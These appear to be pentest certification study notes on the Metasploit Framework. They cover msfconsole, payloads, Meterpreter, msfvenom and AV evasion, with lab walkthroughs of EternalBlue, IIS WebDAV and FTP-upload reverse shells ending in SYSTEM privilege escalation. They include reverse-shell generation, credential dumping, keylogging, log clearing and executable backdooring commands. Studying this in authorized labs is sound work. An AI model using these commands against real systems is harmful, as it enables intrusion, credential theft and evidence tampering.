---
title: "Using the Metasploit Framework"
description: "CPTS field notes for HTB Academy module 09, Using the Metasploit Framework: condensed concepts, exact commands and a cheat sheet."
---

## Overview
Metasploit Framework (MSF) end-to-end: msfconsole's architecture and module system, how to search/select/configure/run modules (exploits, auxiliary, post), payload theory (singles/stagers/stages, encoders), the built-in PostgreSQL database and workspaces, plugins/mixins, session and job management, Meterpreter as the core post-exploitation agent, msfvenom for standalone payload generation, and a high-level look at AV/IDS/IPS evasion. Full walkthroughs covered: EternalBlue (MS17-010) to a SYSTEM Meterpreter shell, an IIS6 WebDAV upload RCE with manual token-stealing + local exploit suggester + privesc, and an FTP-anonymous-upload -> ASPX reverse shell -> KiTrap0D privesc chain.

## Key Concepts

### Philosophy (Preface)
Debate exists over "tool-dependent" pentesting (Metasploit/Burp/Nessus) vs. manual/custom tooling. HTB's framing: deeply knowing a handful of tools beats shallow familiarity with many. Time constraints in real engagements make tool efficiency valuable, but credibility comes from understanding *why* a tool works, not just running it. Mantra: "impress yourself, not the infosec community."

### MSF Pro vs. Framework
Metasploit Pro (commercial, GUI, team collab, built-in reporting) vs. Framework (free, CLI, msfconsole): Framework is what's covered in this module and on the exam.

### Filesystem layout
Default root: `/usr/share/metasploit-framework/`. Key subfolders: `data`, `documentation`, `lib`, `modules` (split into `auxiliary/`, `encoders/`, `evasion/`, `exploits/`, `nops/`, `payloads/`, `post/`), `plugins/`, `scripts/`, `tools/`. User overrides/home-folder mirror lives at `~/.msf4/` (history, local, logos, logs, loot, modules, plugins, store).

### MSF Engagement Structure (5 phases)
Enumeration -> Preparation -> Exploitation -> Privilege Escalation -> Post-Exploitation. Maps module types to phases naturally (auxiliary for enum, exploits+payloads for exploitation, post for privesc/post-ex).

### Module types & path syntax
Path format: `<index> <type>/<os>/<service>/<name>`.

| Type | Directly `use`-able? | Purpose |
|---|---|---|
| Auxiliary | Yes | Scanners, fuzzers, DoS, non-exploit utilities |
| Encoders | No | Obfuscate payload bytes |
| Exploits | Yes | The actual attack |
| NOPs | No | NOP sled generators |
| Payloads | No (chosen via `set payload`) | Code that runs after successful exploitation |
| Plugins | Not applicable (`load`, not `use`) | Third-party software bridged into msfconsole |
| Post | Yes | Post-exploitation modules (run against an existing session) |

Only **Auxiliary**, **Exploits**, and **Post** are initiators you `use` directly: everything else is selected as a sub-component or loaded differently.

### Targets
`show targets` lists an exploit's specific OS/version/configuration combos (e.g. MS12-063 IE UAF module has 6 distinct Target IDs for different IE/Windows combos). `set target <id>` picks one. Underlying theory ties to classic stack buffer overflow concepts: return address, `jmp esp`/`pop-pop-ret` gadget selection differs per target: `msfpescan` can hunt return addresses manually when porting/crafting exploits.

### Payloads: Singles / Stagers / Stages
- Naming convention: a `/` in the payload name signals **staged** (e.g. `windows/shell/bind_tcp`); no `/` segment split signals **single** (e.g. `windows/shell_bind_tcp`).
- **Singles**: fully self-contained, stable, can be large (everything needed is in one blob).
- **Stagers**: small, reliable first-stage code; NX vs NO-NX distinction affects which stager variant MSF auto-selects.
- **Stages**: downloaded by the stager after it connects; this is where Meterpreter/VNC Injection payloads live. For very large stages, a "middle stager" can be used.
- Stage0/Stage1 concept: Stage0 = compact initial shellcode that just opens the connection (small footprint aids AV/IPS evasion); Stage1 = the larger functional payload delivered once the connection is up.
- Reverse connections (target -> attacker) are generally favored over bind because most firewalls trust outbound traffic more than unsolicited inbound.

### Meterpreter payload
DLL-injection-based, memory-resident (no disk artifacts), dynamically loads extensions (e.g. GentilKiwi's Mimikatz/Kiwi plugin) over the wire. Design goals: **Stealthy** (in-memory, process migration, no new process), **Powerful** (channelized comms let you spawn a full shell *inside* Meterpreter over the same encrypted channel), **Extensible** (load new features at runtime without rebuilding).

### Encoders
Historical role: make payloads processor/arch-compatible (x64/x86/sparc/ppc/mips) and strip bad characters (`\x00` etc.) from shellcode. AV-evasion value has diminished: modern engines use heuristics/ML, not pure signature matching. **Shikata Ga Nai** (仕方がない, "it cannot be helped") was historically the best polymorphic XOR additive-feedback encoder but is now reliably detected by most AV (tested live in-module: single-pass encode hit 51/68 on VirusTotal; even 10 iterations didn't meaningfully help). Pre-2015 workflow was `msfpayload | msfencode`; both are now merged into `msfvenom`. `show encoders` inside an exploit context lists only arch/platform-compatible encoders.

### Databases
msfconsole has native PostgreSQL integration for persisting scan/host/service/credential/loot data across a session or engagement.
- Setup: `sudo systemctl start postgresql` -> `sudo msfdb init` -> `msfconsole` or `sudo msfdb run` (auto-connects). `msfdb status` / `msfdb reinit` for troubleshooting (common Bundler/rake error after Metasploit updates, fix by `apt update` then retry init).
- **Workspaces**: think "folders" to segregate hosts/results by engagement, subnet, or client (`workspace`, `workspace -a <name>`, `workspace <name>` to switch, `workspace -d`, `workspace -D` delete all, `workspace -r` rename).
- Import/export: `db_import <file>.xml` (Nmap XML preferred format), `db_export -f xml|pwdump <file>`.
- `db_nmap <flags> <target>` runs Nmap directly inside msfconsole and auto-populates `hosts`/`services`.
- Data tables: `hosts`, `services`, `creds` (full add/filter syntax incl. NTLM/SSH-key/JtR-hash-type support), `loot` (hash dumps, passwd/shadow files, etc.): each has rich filter flags (`-a` add, `-d` delete, `-c` columns, `-S`/`-s` search, `-o` export to CSV).

### Plugins & Mixins
- Plugins are third-party software integrated into msfconsole (Nessus, OpenVAS, NexPose, sqlmap, Mimikatz v1, Incognito, etc.), stored in `/usr/share/metasploit-framework/plugins/`. Load with `load <name>`; each adds its own command set (e.g. `load nessus` -> `nessus_help`, `nessus_connect`, `nessus_policy_list`...). New community plugins are copied as `.rb` files into that same folder.
- Mixins are Ruby's version of multiple-inheritance-via-inclusion (`include ModuleName`): used to add optional features to many classes, or one feature to many classes, without true inheritance. Not something a beginner needs to touch directly, but explains MSF's internal flexibility/complexity.

### Sessions & Jobs
- A **session** is the control interface for a live exploited connection. Background with `[Ctrl+Z]` or `background`/`bg` (Meterpreter). Backgrounded sessions persist until the payload/channel dies.
- `sessions` lists active sessions; `sessions -i <id>` re-attaches.
- Useful post-ex pattern: background a session, `search`/`use` a `post/` module, `set SESSION <id>`, `run`.
- A **job** is a backgrounded *task* (not a session): needed when you can't just Ctrl+C an exploit (e.g. a listener bound to a port you need freed up for another module). `jobs -l` lists, `jobs -k <id>` kills one, `jobs -K` kills all. `exploit -j` runs an exploit/handler as a job instead of attaching interactively.

### MSFVenom
Successor/merge of the old standalone `msfpayload` + `msfencode` tools. One command does payload generation AND encoding/formatting, for any arch/platform/output-format combination (raw, exe, elf, aspx, war, php, perl, js, etc.). AV-evasion-via-encoding-alone is largely obsolete (signature DBs now include most default MSF payload shapes): demonstrated live: a plain `windows/meterpreter/reverse_tcp` exe hit 51/68 detections on VirusTotal even with 10 rounds of `shikata_ga_nai`.

### Firewall / IDS-IPS evasion (high-level)
- **Endpoint protection**: host-local AV/antimalware/firewall/anti-DDoS suites (Avast, ESET NOD32, BitDefender, Malwarebytes...).
- **Perimeter protection**: edge devices controlling public↔private traffic; a **DMZ** sits between them hosting public-facing servers with lower trust than the internal network but higher than the internet.
- **Security policies** = allow/deny ACL-style rules; matched via: Signature-based detection, Heuristic/statistical anomaly detection, Stateful protocol analysis, or live SOC monitoring.
- MSF6 added AES-encrypted Meterpreter tunnels by default: helps defeat network-based signature IDS/IPS on the wire, but doesn't help once the file itself lands on disk pre-execution (still fingerprintable).
- **Backdoored executables**: `msfvenom -x <legit.exe> -k ...` injects a payload into a real executable's template; `-k` keeps the original program's normal behavior running in its own thread while the payload runs in a separate thread, avoiding obvious "nothing happened" suspicion. CLI-launched backdoored executables can still visibly pop an extra window.
- **Archiving**: password-protecting + renaming away the `.rar`/`.zip` extension defeats some AV static scanning (locked archives get flagged as "unscannable" in the AV console but not auto-blocked): demonstrated going from 11/59 detections (raw encoded payload) down to 0/49 after double-archiving with password + extension removed.
- **Packers** (UPX, Enigma Protector, MPRESS, Themida, etc.) compress payload+decompression stub into one binary, adding another obfuscation layer; see the PolyPack project for more.
- **Exploit coding**: randomizing buffer offsets/target definitions (the `Offset` field in a module's `Targets` array) and avoiding obvious NOP sled patterns helps dodge IDS/IPS signature matches on BoF-style exploit traffic.
- Real-world case referenced: the 2017 Equifax breach: Apache Struts RCE + months of undetected DNS exfiltration.
- This module covers evasion only at a conceptual level; deeper/practical evasion is explicitly deferred to later modules.

### MSF6 (August 2020) update highlights
- End-to-end AES encryption across **all** Meterpreter implementations (Windows, Python, Java, Mettle, PHP), not just Windows.
- SMBv3 client support added.
- New polymorphic Windows shellcode generation routine (shuffles instructions per-build) for better evasion.
- Cleaner payload artifacts: DLL functions resolved by ordinal instead of name; `ReflectiveLoader` export name removed from binaries; Meterpreter commands now encoded as integers instead of strings (harder to signature-match).
- Old Mimikatz extension replaced by **Kiwi** (loading `mimikatz` now loads `kiwi`).
- MSF5 sessions/payloads are **not compatible** with MSF6: mixing versions breaks communication.

## Tools & Commands

### MSFconsole: module discovery & usage
```
show exploits / show payloads / show auxiliary / show encoders
search <keyword>                      # supports filters: aka, author, arch, bid, cve, edb,
                                       #   check, date, description, fullname, mod_time, name,
                                       #   path, platform, port, rank, ref, reference, target, type
                                       # and sort columns
use <name|number>                     # load a module
info                                   # info on loaded module
show targets / set target <id>
show options / show advanced
grep <term> show payloads             # filter any show/search output inside msfconsole
grep -c <term> show payloads          # count matches
grep <term1> grep <term2> show payloads   # chained filters
```

### Setting options
```
set LHOST <ip>
set RHOST(S) <ip>
setg LHOST/RHOST <value>              # set globally across all loaded modules
set payload <name|number>
ifconfig                              # usable directly inside msfconsole to check your own IP
```

### Running the exploit
```
check                                  # test vulnerability without exploiting (not all modules support it)
run / exploit
exploit -j                             # run as background job
exploit -z                             # don't auto-interact with resulting session
exploit -e <encoder>
exploit -h
```

### Sessions
```
sessions                               # list active sessions
sessions -i <id>                       # interact with a session
background / bg                        # (inside Meterpreter) background current session, or Ctrl+Z
```

### Jobs
```
jobs -l                                # list running jobs
jobs -i <id>                           # detailed info on a job
jobs -k <id>                           # kill by job ID/range
jobs -K                                # kill all jobs
jobs -P                                # persist running jobs across restart
```

### Database
```
sudo systemctl start postgresql
sudo msfdb init / msfdb status / msfdb reinit / sudo msfdb run
help database
db_connect / db_disconnect
db_import <file.xml>
db_export -f xml|pwdump <file>
db_nmap <nmap-flags> <target>
db_rebuild_cache
workspace / workspace -a <name> / workspace <name> / workspace -d <name> / workspace -D / workspace -r
hosts [-a/-d/-c cols/-u/-o file/-O col/-S search]
services [-a/-d/-c cols/-s name/-p port/-r proto/-u/-o file]
creds [add user:... password:... / ntlm:.../ ssh-key:.../ hash:... jtr:...] [-d] [-P/-p/-s/-u/-t/-O/-v]
loot [-a -f <file> -i <info> -t <type>] [-d] [-S search]
```

### Plugins
```
ls /usr/share/metasploit-framework/plugins
load <plugin_name>                     # e.g. load nessus
nessus_help                            # example plugin-specific help menu
```

### Meterpreter: core
```
help
sysinfo
ps
migrate <pid>
shell                                  # drop to native cmd/sh, same privilege level
getuid                                 # NOTE: use this, not `whoami` -- whoami fails in Meterpreter
cd / ls
background / bg
```

### Meterpreter: privilege escalation / tokens
```
use priv
getsystem
getprivs
use incognito
list_tokens -u / list_tokens -g
impersonate_token <DOMAIN\USERNAME>
steal_token <pid>
drop_token
rev2self
```

### Meterpreter: loot / recon / persistence
```
hashdump
lsa_dump_sam
lsa_dump_secrets
reg <command>
screenshot
upload <file> / download <file>
keyscan_start / keyscan_dump / keyscan_stop
add_user <username> <password> -h <ip>
setdesktop <number>
uictl enable <keyboard|mouse>
```

### Meterpreter: sniffing
```
use sniffer
sniffer_interfaces
sniffer_start <id> <buffer>
sniffer_dump <id> <pcap>
sniffer_stats <id>
sniffer_stop <id>
```

### Meterpreter: anti-forensics (authorization required!)
```
clearev
timestomp
reboot
```

### MSFVenom
```
msfvenom -l payloads                                    # list payloads
msfvenom -a x86 --platform windows -p <payload> LHOST=... LPORT=... -f <format> [-e <encoder>] [-i <iterations>] [-b "\x00"] [-o <outfile>]
msfvenom -p windows/meterpreter/reverse_tcp LHOST=.. LPORT=.. -f aspx > shell.aspx
msfvenom -p <payload> -k -x <template.exe> -e x86/shikata_ga_nai -a x86 --platform windows -o out.exe -i 5
                                                          # -k = keep template's own code running in separate thread
```

### Searchsploit / module porting
```
searchsploit <term>
searchsploit -t <term> --exclude=".py"                  # filter by type, exclude extensions
cp <exploit>.rb /usr/share/metasploit-framework/modules/exploits/<os>/<service>/<name>.rb
                                                          # naming: snake_case, alphanumeric + underscores only
msfconsole -m /usr/share/metasploit-framework/modules/   # load extra module path at launch
loadpath /usr/share/metasploit-framework/modules/        # load additional modules at runtime
reload_all                                                # rescan for newly added modules
```

## Enumeration
`db_nmap` integrates scanning directly into an MSF workspace, auto-populating `hosts`/`services`. `auxiliary/scanner/*` modules cover service-specific checks. Post-exploitation recon modules: `post/multi/recon/local_exploit_suggester` (automated local privesc candidate finder), `post/linux/gather/enum_nagios_xi`-style enumerators for specific apps.

## Exploitation / Technique Walkthrough

### EternalBlue (MS17-010) -> Meterpreter -> SYSTEM
`search eternalblue` / `use 0` -> `set RHOSTS` / `setg RHOSTS`, `setg LHOST` -> `show payloads` -> `grep meterpreter show payloads` -> `set payload windows/x64/meterpreter/reverse_tcp` -> `ifconfig` (confirm LHOST) -> `run` -> lands a Meterpreter session directly as `NT AUTHORITY\SYSTEM` (`getuid`, not `whoami`).

### IIS 6.0 WebDAV upload RCE (CVE-2017-7269) + manual privesc
`db_nmap -sV -p- -T5 -A <target>` finds IIS 6.0 -> `search iis_webdav_upload_asp` -> `use 0` -> `set RHOST`/`set LHOST tun0` -> `run` -> Meterpreter lands but `getuid` fails (access denied) -> `ps` to find a higher-priv process (e.g. `wmiprvse.exe` running as `NT AUTHORITY\NETWORK SERVICE`) -> `steal_token <pid>` -> `getuid` confirms new context -> explore filesystem, hit an access-denied folder -> `bg` the session -> `search local_exploit_suggester` -> `use` it, `set SESSION <id>` -> `run` -> pick a suggested local exploit (e.g. `ms15_051_client_copy_image`) -> `set session`, `set LHOST`, `run` -> new Meterpreter session as `NT AUTHORITY\SYSTEM` -> `hashdump`, `lsa_dump_sam`, `lsa_dump_secrets` to harvest credential material for further pivoting.

### FTP-anonymous-upload -> ASPX reverse shell -> KiTrap0D privesc
`nmap` finds anonymous FTP + IIS 7.5 web root serving the same `/uploads` directory -> generate `msfvenom -p windows/meterpreter/reverse_tcp LHOST=... LPORT=... -f aspx > reverse_shell.aspx` -> FTP `put reverse_shell.aspx` -> set up `use multi/handler`, `set LHOST/LPORT`, `run` -> browse to the uploaded `.aspx` URL to trigger it -> session lands as `IIS APPPOOL\Web` (low-priv) -> `search local exploit suggester` -> run it against the session -> multiple candidates returned -> `use exploit/windows/local/ms10_015_kitrap0d`, `set SESSION`, `set LPORT`, `run` -> new session as `NT AUTHORITY\SYSTEM`.

### Nagios3 / Bludit: porting a non-default module
Not in official MSF repo -> `searchsploit nagios3` / `searchsploit -t Nagios3 --exclude=".py"` finds a `.rb` PoC on ExploitDB -> copy into the right `modules/exploits/<os>/<service>/` subfolder with a proper snake_case filename -> `reload_all` or restart msfconsole with `-m <path>` -> `use` it like any built-in module. For a fully custom port (e.g. Bludit auth bruteforce bypass), reuse an existing similar module as Ruby boilerplate, adjust the `include` mixins (`Msf::Exploit::Remote::HttpClient`, `Msf::Exploit::PhpEXE`, `Msf::Auxiliary::Report`, dropping ones not needed like `FileDropper`), fill in `Name`/`Description`/`References`/`Targets`/`register_options`, then write the actual exploit logic in Ruby.

## Privilege Escalation Notes
- `post/multi/recon/local_exploit_suggester` automates checking a session against dozens of known local Windows privesc modules: results aren't 100% reliable (some report "service running, could not be validated" vs. "target appears vulnerable"); expect to try several candidates.
- `steal_token <pid>` is a fast, no-password-needed way to escalate from a low-priv web/service account context to the context of any other process you can see in `ps`: a key manual technique when `getsystem`/suggester-based privesc doesn't immediately land.
- Still cross-reference with manual techniques in **Windows Privilege Escalation** (26): automated tools can miss paths or get flagged by EDR.

## Cheat Sheet / Quick Reference
- Core loop for any module type: `search` -> `use` -> `show options` -> `set RHOSTS/LHOST/...` -> `check` (if supported) -> `set payload` -> `run`/`exploit`.
- `grep <term> show payloads` (and chainable `grep`) filters any msfconsole listing output.
- `db_nmap` + workspaces keep an entire engagement's hosts/services/creds queryable from inside msfconsole.
- `sessions -i <id>` / `bg` / `jobs -l` / `jobs -K`: sessions are live channels, jobs are backgrounded tasks; know the difference when a port needs freeing.
- Payload naming: `/` segments = staged; no split = single/stageless.
- In Meterpreter, use `getuid`, never `whoami` (fails silently/errors).
- `steal_token <pid>` from `ps` output is a fast token-based privesc/lateral-move technique.
- MSFvenom AV-evasion-by-encoding-alone is largely dead; archiving+extension-removal and template-backdooring buy more real-world mileage, and only partially.
- MSF5 and MSF6 payloads/sessions are NOT cross-compatible.

## Related HTB Machines / Labs
- Builds directly on the MS17-010/EternalBlue and rConfig RCE examples from **Shells & Payloads** (08).
- Dante Pro Lab explicitly recommended for deeper Metasploit + pivoting practice.
- Any HTB box tagged for Metasploit use is good practice per the module's closing notes.

## Gotchas & Lessons Learned
- Anti-forensics commands (`clearev`, `timestomp`) are real evidence-tampering actions: only ever use them with explicit written authorization in the RoE, and document every use for the report regardless.
- `whoami` fails inside Meterpreter: always use `getuid`.
- Encoding a payload (even many iterations of shikata_ga_nai) is not sufficient AV evasion on its own anymore: verify evasion claims against an actual detection sample rather than assuming.
- MSF5-generated payloads/sessions will not work against an MSF6 listener and vice versa: check version compatibility when picking up someone else's payload or resuming an old engagement.
- A backdoored/uploaded helper file left behind on a target (e.g. the uploaded `.aspx`/`.txt` webshell file during exploitation) is a forensic trace: note deletion attempts can fail on permissions (403 Forbidden), so always account for and document residual artifacts.
